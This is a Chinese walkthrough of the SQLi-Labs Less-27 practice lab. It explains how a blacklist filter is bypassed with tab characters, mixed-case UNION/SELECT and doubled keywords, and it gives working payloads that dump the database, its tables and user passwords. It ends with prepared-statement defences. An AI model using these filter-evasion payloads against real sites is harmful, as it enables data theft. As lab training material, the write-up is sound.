# SQLi-Labs Less-27 大小写与空格绕过 通关笔记

> L27 把 `union`、`select`、空格、注释全过滤了。
>
> **但过滤清单是"写死的几个大小写组合"——混着写就绕过了。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-27 (Trick with SELECT & UNION) |
| 地址 | `http://localhost/sqli-labs/Less-27/` |
| 参数 | GET `id` |
| 回显位 | ✅ 有 |
| 过滤 | 见下表 |

---

## 二、过滤清单（源码）

```php
$id = preg_replace('/[\/\*]/', "", $id);   // /*
$id = preg_replace('/[--]/',    "", $id);   // 连单个 - 也会被删
$id = preg_replace('/[#]/',     "", $id);   // #
$id = preg_replace('/[ +]/',    "", $id);   // 空格和 +
$id = preg_replace('/select/m', "", $id);
$id = preg_replace('/[ +]/',    "", $id);
$id = preg_replace('/union/s',  "", $id);
$id = preg_replace('/select/s', "", $id);
$id = preg_replace('/UNION/s',  "", $id);
$id = preg_replace('/SELECT/s', "", $id);
$id = preg_replace('/Union/s',  "", $id);
$id = preg_replace('/Select/s', "", $id);
```

### 2.1 三个重要发现

| 发现 | 说明 |
| --- | --- |
| `/[--]/` 匹配**单个** `-` | **`-1` 里的负号会被删！** |
| 只过滤了 6 种大小写 | **`UnIoN` 这种混合写法能过** |
| 只过滤空格和 `+` | **Tab（`%09`）能过** |

**整个关卡的突破口就是这三条。**

---

## 三、我的解题步骤

### 步骤 1：不能再用 `-1`

**因为 `-` 被删，`-1` 会变成 `1`。**

**后果：`id='1'` 直接命中 Dumb，union 的结果排在第二行，页面不显示。**

**改用一个大数字：**

```
id=999999'
```

**这样第一条查询为空，union 的结果就在第一行。**

### 步骤 2：用 Tab 代替空格

```
%09
```

**实测：**

```
?id=1'%09||%09'1'='1
```

**返回 Dumb，说明 Tab 和 `||` 都能用。**

### 步骤 3：混合大小写绕过 union/select

**过滤清单只有：`select`、`union`、`SELECT`、`UNION`、`Select`、`Union`**

**`UnIoN` 和 `SeLeCt` 都不在清单里。**

```
?id=999999'%09UnIoN%09SeLeCt%091,0x41424344,3%09||%09'1'='2
```

**实测：页面出现了 `ABCD`（我用的标记值）。**

**union 成功执行。**

### 步骤 4：爆库名

```
?id=999999'%09UnIoN%09SeLeCt%091,database(),3%09||%09'1'='2
```

**返回：**

```
security
```

### 步骤 5：爆表名

```
?id=999999'%09UnIoN%09SeLeCt%091,group_concat(table_name),3
%09from%09infoorrmation_schema.tables
%09where%09table_schema=database()%09||%09'1'='2
```

> `information_schema` 含 `or`，要双写成 `infoorrmation_schema`（L25 学过）

**返回：**

```
emails,referers,uagents,users
```

### 步骤 6：爆字段

```
?id=999999'%09UnIoN%09SeLeCt%091,group_concat(column_name),3
%09from%09infoorrmation_schema.columns
%09where%09table_name='users'%09||%09'1'='2
```

### 步骤 7：爆数据

**注意 `password` 含 `or`，要写 `passwoorrd`：**

```
?id=999999'%09UnIoN%09SeLeCt%091,group_concat(username,0x3a,passwoorrd),3
%09from%09users%09||%09'1'='2
```

---

## 四、原理分析

### 4.1 为什么混合大小写能过

```php
preg_replace('/union/s', "", $id);   // 只匹配全小写
preg_replace('/Union/s', "", $id);   // 只匹配首字母大写
preg_replace('/UNION/s', "", $id);   // 只匹配全大写
```

**`UnIoN` 三个都不匹配。**

**这是"黑名单写得不全"的典型例子。**

### 4.2 为什么 Tab 能过

```php
preg_replace('/[ +]/', "", $id);   // 只删 空格 和 +
```

**`[ +]` 是字符类，包含"空格"和"加号"，不含 Tab。**

**所以 `%09`（Tab）能当空格用。**

### 4.3 为什么 `-` 会被删

```php
preg_replace('/[--]/', "", $id);
```

**`[--]` 是字符类，`-` 在开头和结尾都算字面量。**

**所以它匹配的是"一个 `-`"，不是"`--`"。**

**这是个 bug——作者以为在删注释符，实际把所有减号都删了。**

### 4.4 为什么用 `|| '1'='2` 收尾

**注释被删了，没法注释。**

**只能把模板末尾的 `'` 配对掉：**

```sql
WHERE id='999999' UNION SELECT 1,2,3 || '1'='2'
```

**`'1'='2'` 恒假，不影响 union 的结果，但把引号配平了。**

---

## 五、踩坑

### 坑 1：用 `-1`

**会被删成 `1`，然后第一条查询命中 Dumb，union 结果看不到。**

**用 `999999`。**

### 坑 2：只用了全小写 union

**会被删光。**

### 坑 3：用空格分隔

**会被删光，必须用 `%09`。**

### 坑 4：`information_schema` 没双写

**会变成 `infmation_schema`。**

### 坑 5：`password` 没双写

**会变成 `passwrd`。**

---

## 六、防御

**这关再次说明：黑名单防御不可靠。**

```php
// 只写几种大小写，等于没写
preg_replace('/union/s', "", $id);
```

**正解：**

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id=? LIMIT 0,1");
$stmt->bind_param('s', $id);
$stmt->execute();
```

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 过滤 | union/select（6 种写法）、空格、`/*`、`--`、`#`、`-` |
| 空格绕过 | **Tab `%09`** |
| 关键词绕过 | **混合大小写 `UnIoN`** |
| 数字绕过 | **用 `999999` 代替 `-1`** |
| 收尾 | `\|\| '1'='2` |
| 结果 | `security` + 表名 + 字段 + 数据 |

**一句话**：

> **黑名单只写了 6 种大小写，却有无穷多种混合写法。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [PHP: preg_replace](https://www.php.net/manual/zh/function.preg-replace.php)
